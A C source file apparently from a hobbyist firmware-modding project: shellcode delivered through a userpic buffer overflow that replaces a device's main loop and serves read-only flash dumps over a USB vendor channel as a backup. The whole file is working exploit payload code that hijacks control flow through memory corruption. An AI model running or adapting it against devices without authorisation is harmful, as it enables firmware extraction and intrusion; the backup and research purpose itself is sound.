/*
 * Firmware-backup shellcode for the userpic overflow PoC.
 *
 * Unlike shellcode_led.c (fire once, then reset), this one never returns:
 * it takes over the main loop and becomes a resident "peek server". The USB
 * OTG interrupt keeps running, so the host can read all of flash out over the
 * vendor channel and save a backup BEFORE the risky flash-mod step — with no
 * SWD probe. See poc_userpic_overflow.py --dump.
 *
 * How it works
 * ------------
 * The stock firmware's vendor-command path drops an incoming SET_FEATURE
 * report into g_vendor_cmd_buffer and raises a "pending" flag at buf[0]; its
 * main loop then dispatches the command and the next GET_FEATURE ships the
 * buffer back. We replace that main loop: we watch buf[0] ourselves and, for
 * the 0xEB PEEK command, answer it exactly like the patch's mem_handle_peek
 * (patch/memaccess.h) — so the host side is the unmodified peek protocol
 * (iot_driver peek / the Python loop in the PoC).
 *
 * We only ever READ flash here (never write, never poke), so there is no risk
 * to the device: a backup cannot brick anything. The host verifies the dump
 * against firmware_reconstructed.bin and refuses a bad one.
 *
 * Watchdog: this firmware shows no watchdog setup or feed anywhere in the
 * image, so replacing the main loop does not starve one. If some build did
 * enable a watchdog, the takeover resets mid-dump — which the host catches as
 * a short read and fails safe (aborts, recommend SWD). Feeding it from here
 * was dropped on purpose: the 16 bytes it cost no longer fit the shellcode in
 * the staging slot that keeps poc_userpic_overflow.py's chunk 6 empty (its
 * proven trigger), and a fed watchdog would only trade one safe failure for a
 * more fragile one.
 *
 * Load address: the PoC stages this past the overwritten return slot, at a
 * 4-byte-aligned SRAM address (cmd_buf+0xE4). Alignment matters because the
 * literal pool is read PC-relative ((PC & ~3) + imm); the blob is otherwise
 * position-independent (relative branches, absolute pool constants).
 *
 * Reply layout (host sees resp[N] = buf[N+2], same as memaccess.h):
 *   buf[2]  command echo (0xEB)
 *   buf[3]  status (0 ok, 1 bad range, 2 bad args)
 *   buf[4]  length
 *   buf[5]  nonce echo
 *   buf[6..9] address echo (LE)
 *   buf[10..] data
 *
 * Build:  make shellcode_dump
 * Output: shellcode_dump.bin (loaded by poc_userpic_overflow.py --dump)
 */
#include "fw_v407_macro.h"

#define PEEK_CMD        0xEB
#define PEEK_MAX_LEN    48u

void __attribute__((noreturn, section(".text.entry")))
shellcode_entry(void)
{
    volatile uint8_t *buf = g_vendor_cmd_buffer;  /* 0x200082DC */

    for (;;) {
        if (buf[0] == 0)          /* no command pending */
            continue;

        if (buf[2] == PEEK_CMD) {
            uint32_t addr = (uint32_t)buf[3] | ((uint32_t)buf[4] << 8) |
                            ((uint32_t)buf[5] << 16) | ((uint32_t)buf[6] << 24);
            uint32_t len   = buf[7];
            uint8_t  nonce = buf[10];
            uint32_t off   = addr - 0x08000000u;  /* wraps high for addr<base */
            uint8_t  status;

            /* Flash only: 0x08000000 .. 0x08040000 (256 KB). No peripheral
             * reads here, so no bus-fault risk and no whitelist table. The
             * off-based test rejects below-base (off wraps huge) and past-end
             * without an addr+len that could overflow. */
            if (len == 0 || len > PEEK_MAX_LEN) {
                status = 2;       /* bad args */
                len = 0;
            } else if (off >= 0x40000u || len > 0x40000u - off) {
                status = 1;       /* bad range */
                len = 0;
            } else {
                status = 0;
            }

            /* Source is flash, never the buffer itself, so we can copy
             * straight into the reply without a temp. */
            for (uint32_t i = 0; i < len; i++)
                buf[10 + i] = *(volatile uint8_t *)(addr + i);

            buf[3] = status;
            buf[4] = (uint8_t)len;
            buf[5] = nonce;
            buf[6] = (uint8_t)addr;
            buf[7] = (uint8_t)(addr >> 8);
            buf[8] = (uint8_t)(addr >> 16);
            buf[9] = (uint8_t)(addr >> 24);
        }

        buf[0] = 0;               /* mark consumed */
    }
}
